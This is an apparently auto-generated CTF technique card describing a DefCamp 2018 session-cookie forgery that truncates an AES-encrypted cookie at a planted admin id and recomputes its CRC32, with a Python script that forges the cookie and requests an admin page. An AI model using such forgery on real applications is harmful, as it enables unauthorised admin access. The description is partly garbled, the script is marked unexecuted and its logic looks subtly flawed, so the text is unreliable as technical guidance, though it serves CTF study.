# CTF Web - JWT & JWE Token Attacks - AES Cookie Length-Field Truncation + CRC32 Swap (DefCamp 2018)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-25F1D3480DEE0495`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-jwt.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-jwt.md#aes-cookie-length-field-truncation-crc32-swap-defcamp-2018
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

A session cookie has the shape AES(key¡value÷...¡)++. The application parses the decrypted blob up to bytes and trusts a CRC32 checksum for integrity. During registration the attacker controls the plaintext: embed id¡1¡ early in the username, shorten to truncate at that point, and recompute the CRC32 over the shortened payload. The deserializer now sees id=1 (admin) and the CRC32 check still passes because CRC32 is not a MAC.

## Concept

Apply the documented AES Cookie Length-Field Truncation + CRC32 Swap (DefCamp 2018) technique when a challenge shows the same pattern.

## Objective

Apply the documented AES Cookie Length-Field Truncation + CRC32 Swap (DefCamp 2018) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- A session cookie has the shape AES(key¡value÷...¡)++. The application parses the decrypted blob up to bytes and trusts a CRC32 checksum for integrity. During registration the attac
- AES Cookie Length-Field Truncation + CRC32 Swap (DefCamp 2018)

## Tools

python

## Phases

### analysis: Recognize AES Cookie Length-Field Truncation + CRC32 Swap (DefCamp 2018)

A session cookie has the shape AES(key¡value÷...¡)++. The application parses the decrypted blob up to bytes and trusts a CRC32 checksum for integrity. During registration the attacker controls the plaintext: embed id¡1¡ early in the username, shorten to truncate at that point, and recompute the CRC32 over the shortened payload. The deserializer now sees id=1 (admin) and the CRC32 check still passes because CRC32 is not a MAC.

### exploitation: AES Cookie Length-Field Truncation + CRC32 Swap (DefCamp 2018)

Apply the documented aes cookie length-field truncation + crc32 swap (defcamp 2018) technique with challenge-specific parameters and inspect the result.

```python
import struct, zlib, requests, base64

# 1. Register with a username that embeds the target field early.
#    The challenge stores fields as key\xa1value\xf7, AES-encrypts them,
#    then appends a 2-byte length and a 4-byte CRC32.
payload_fields = b"name\xa1attacker\xf7id\xa11\xf7role\xa1user\xf7"
# 2. Grab the encrypted cookie the server set.
sess = requests.Session()
sess.post("http://target/register",
          data={"user": "attacker", "pass": "x", "payload": payload_fields})
cookie = base64.b64decode(sess.cookies["session"])
ct, rest = cookie[:-6], cookie[-6:]          # split off length + CRC32
# 3. Truncate: keep only bytes up to and including "id\xa11\xf7"
truncated_plain = b"name\xa1attacker\xf7id\xa11\xf7"
new_len = struct.pack("<H", len(truncated_plain))
new_crc = struct.pack("<I", zlib.crc32(ct[: len(truncated_plain)]))
forged = base64.b64encode(ct[: len(truncated_plain)] + new_len + new_crc)
sess.cookies["session"] = forged.decode()
print(sess.get("http://target/admin").text)
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-jwt.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-jwt.md#aes-cookie-length-field-truncation-crc32-swap-defcamp-2018

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
